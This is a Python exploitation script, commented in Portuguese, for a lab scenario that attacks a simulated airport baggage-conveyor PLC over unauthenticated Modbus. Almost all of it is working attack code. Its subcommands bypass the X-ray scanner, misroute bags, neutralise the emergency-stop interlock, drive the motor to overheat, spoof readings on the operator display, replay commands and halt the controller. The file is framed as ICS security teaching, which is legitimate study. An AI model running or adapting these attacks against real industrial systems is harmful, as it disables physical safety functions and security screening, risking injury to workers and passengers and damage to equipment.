#!/usr/bin/env python3
"""
============================================================================
 KIT DE EXPLORACAO OT - LABORATORIO DE BAGAGENS (Cenario 2)
 -> No projeto: analysis/ot_exploits.py
============================================================================

USO RESTRITO A LABORATORIO
--------------------------
Este script demonstra ataques de OT/ICS contra o SEU PROPRIO PLC simulado
(plc/plc_server.py), em ambiente isolado, para fins de estudo. NAO use contra
qualquer sistema que voce nao controle. As tecnicas abaixo so funcionam porque
o Modbus, por design, NAO tem autenticacao, criptografia nem integridade.

Cada subcomando corresponde a uma vulnerabilidade de OT catalogada em
VULNERABILITIES.md, com a tecnica MITRE ATT&CK for ICS associada.

Requer:  pip install pymodbus==3.6.9
Exemplos:
    python ot_exploits.py recon
    python ot_exploits.py scanner-bypass
    python ot_exploits.py misroute --gate 1
    python ot_exploits.py disable-safety
    python ot_exploits.py overspeed
    python ot_exploits.py false-data
    python ot_exploits.py replay
    python ot_exploits.py dos
    python ot_exploits.py reset            # restaura estado seguro (cleanup)
============================================================================
"""

import argparse
import time
from pymodbus.client import ModbusTcpClient

# Mapa de registros (espelha o PLC)
SPEED, RUN, DIV1, DIV2, SCANNER, ESTOP = 0, 1, 2, 3, 4, 5
BAG_COUNT, SECONDARY, TEMP, MODE, HALT, SPEED_LIMIT, FAULT = 6, 7, 8, 9, 10, 11, 12
C_ALARM, C_GATE_A_LOCK, C_MAINT_OVERRIDE = 0, 1, 2


def connect(host, port):
    c = ModbusTcpClient(host, port=port, timeout=2)
    if not c.connect():
        raise SystemExit("[!] Sem conexao com o PLC em %s:%s" % (host, port))
    return c


def dump(c):
    rr = c.read_holding_registers(0, count=13)
    cc = c.read_coils(0, count=3)
    r = rr.registers
    print("  speed=%s limit=%s run=%s scanner=%s estop=%s temp=%s fault=%s halt=%s"
          % (r[SPEED], r[SPEED_LIMIT], r[RUN], r[SCANNER], r[ESTOP], r[TEMP],
             r[FAULT], r[HALT]))
    print("  div1=%s div2=%s bags=%s secondary=%s | override=%s"
          % (r[DIV1], r[DIV2], r[BAG_COUNT], r[SECONDARY], int(cc.bits[2])))


# ---------------------------------------------------------------------------
# T0846/T0855 - Leitura nao autorizada (reconhecimento)
# VULN-OT-01: Modbus sem autenticacao -> qualquer cliente le tudo.
# ---------------------------------------------------------------------------
def cmd_recon(c, args):
    print("[*] Estado atual do PLC (leitura nao autenticada):")
    dump(c)


# ---------------------------------------------------------------------------
# T0855 - Unauthorized Command Message: bypass do scanner de raio-X
# VULN-OT-02: SCANNER_MODE gravavel -> burlar inspecao secundaria.
# ---------------------------------------------------------------------------
def cmd_scanner_bypass(c, args):
    print("[*] Forcando scanner para BYPASS (sem inspecao)...")
    c.write_register(SCANNER, 2)
    time.sleep(1)
    dump(c)
    print("[+] Bagagens agora passam sem inspecao secundaria (VULN-OT-02).")


# ---------------------------------------------------------------------------
# T0855 - Manipulacao do desviador: redirecionar mala para outro destino/voo
# VULN-OT-03: DIVERTER gravavel -> roteamento adulterado.
# ---------------------------------------------------------------------------
def cmd_misroute(c, args):
    print("[*] Redirecionando bagagem (desviador 2 -> %s)..." % args.gate)
    c.write_register(DIV2, int(args.gate))
    time.sleep(1)
    dump(c)
    print("[+] Mala desviada do fluxo normal (VULN-OT-03).")


# ---------------------------------------------------------------------------
# T0858 / T0800 - Anular funcao de seguranca (E-STOP) via override
# VULN-OT-04: MAINT_OVERRIDE anula o intertravamento de E-STOP.
# ---------------------------------------------------------------------------
def cmd_disable_safety(c, args):
    print("[*] Ativando MAINT_OVERRIDE e mantendo esteira mesmo com E-STOP...")
    c.write_coil(C_MAINT_OVERRIDE, True)   # anula intertravamento
    c.write_register(ESTOP, 1)             # operador aciona parada...
    c.write_register(RUN, 1)               # ...mas a esteira segue rodando
    c.write_register(SPEED, 70)
    time.sleep(2)
    dump(c)
    print("[+] E-STOP foi neutralizado: risco fisico para operadores (VULN-OT-04).")


# ---------------------------------------------------------------------------
# T0836 - Modificar parametro: remover limite de velocidade -> dano fisico
# VULN-OT-05: MAX_SPEED_LIMIT gravavel -> overspeed e queima do motor.
# ---------------------------------------------------------------------------
def cmd_overspeed(c, args):
    print("[*] Removendo limite de seguranca e forcando overspeed...")
    c.write_register(SPEED_LIMIT, 100)  # eleva o teto de seguranca
    c.write_register(ESTOP, 0)
    c.write_register(RUN, 1)
    c.write_register(SPEED, 100)        # acima do limite original (80)
    print("    Aguardando sobreaquecimento do motor...")
    for _ in range(30):
        time.sleep(1)
        r = c.read_holding_registers(0, count=13).registers
        print("    temp=%sC fault=%s" % (r[TEMP], r[FAULT]))
        if r[FAULT] == 1:
            print("[+] Motor em FALHA por sobreaquecimento - dano fisico (VULN-OT-05).")
            return
    print("[i] Sem falha no periodo observado; aumente o tempo.")


# ---------------------------------------------------------------------------
# T0856 - Spoof Reporting Message: injetar dados falsos para enganar a HMI
# VULN-OT-06: sem integridade -> operador ve estado FALSO.
# ---------------------------------------------------------------------------
def cmd_false_data(c, args):
    print("[*] Injetando valores falsos (temperatura/contador) na HMI...")
    # Mantem o motor perigoso, mas reporta temperatura "normal" para a HMI.
    c.write_register(TEMP, 40)
    c.write_register(BAG_COUNT, 0)
    time.sleep(1)
    dump(c)
    print("[+] HMI exibira dados falsificados (VULN-OT-06). Obs.: o loop do PLC")
    print("    pode sobrescrever; em sistemas reais o atacante reescreve em laco.")


# ---------------------------------------------------------------------------
# T0801/T0856 - Replay: regravar comandos legitimos capturados
# VULN-OT-07: sem numero de sequencia/timestamp -> replay aceito.
# ---------------------------------------------------------------------------
def cmd_replay(c, args):
    print("[*] Demonstrando replay (sem anti-replay no Modbus)...")
    # 1) "Captura": registramos uma escrita legitima (ex.: BYPASS do scanner).
    captured = [(SCANNER, 2)]
    print("    [captura] comando legitimo observado: write HR[%s]=%s" % captured[0])
    # 2) Operador reverte para estado seguro.
    c.write_register(SCANNER, 1)
    print("    [estado] scanner devolvido a NORMAL pelo operador.")
    time.sleep(1)
    # 3) Replay do frame capturado, sem qualquer credencial -> aceito.
    for addr, val in captured:
        c.write_register(addr, val)
    print("    [replay] comando reenviado.")
    time.sleep(1)
    dump(c)
    print("[+] O comando antigo foi reaceito pelo PLC (VULN-OT-07).")


# ---------------------------------------------------------------------------
# T0814 - Denial of Service: halt do controlador
# VULN-OT-08: CONTROLLER_HALT gravavel -> congela o processo.
# ---------------------------------------------------------------------------
def cmd_dos(c, args):
    print("[*] Enviando comando de HALT ao controlador...")
    c.write_register(HALT, 1)
    time.sleep(1)
    dump(c)
    print("[+] Controlador congelado: negacao de servico (VULN-OT-08).")
    print("    Use 'reset' para restaurar.")


# ---------------------------------------------------------------------------
# Cleanup: restaura estado seguro do lab.
# ---------------------------------------------------------------------------
def cmd_reset(c, args):
    print("[*] Restaurando estado seguro...")
    c.write_register(HALT, 0)
    c.write_coil(C_MAINT_OVERRIDE, False)
    c.write_register(ESTOP, 0)
    c.write_register(SCANNER, 1)
    c.write_register(SPEED_LIMIT, 80)
    c.write_register(SPEED, 60)
    c.write_register(DIV2, 0)
    c.write_register(FAULT, 0)
    c.write_register(TEMP, 35)
    c.write_register(RUN, 1)
    time.sleep(1)
    dump(c)
    print("[+] Lab restaurado.")


COMMANDS = {
    "recon": cmd_recon,
    "scanner-bypass": cmd_scanner_bypass,
    "misroute": cmd_misroute,
    "disable-safety": cmd_disable_safety,
    "overspeed": cmd_overspeed,
    "false-data": cmd_false_data,
    "replay": cmd_replay,
    "dos": cmd_dos,
    "reset": cmd_reset,
}


def main():
    p = argparse.ArgumentParser(description="Kit de exploracao OT (lab de bagagens)")
    p.add_argument("command", choices=COMMANDS.keys())
    p.add_argument("--host", default="127.0.0.1")
    p.add_argument("--port", type=int, default=5020)
    p.add_argument("--gate", default=1, help="destino do desviador (misroute)")
    args = p.parse_args()

    c = connect(args.host, args.port)
    try:
        COMMANDS[args.command](c, args)
    finally:
        c.close()


if __name__ == "__main__":
    main()
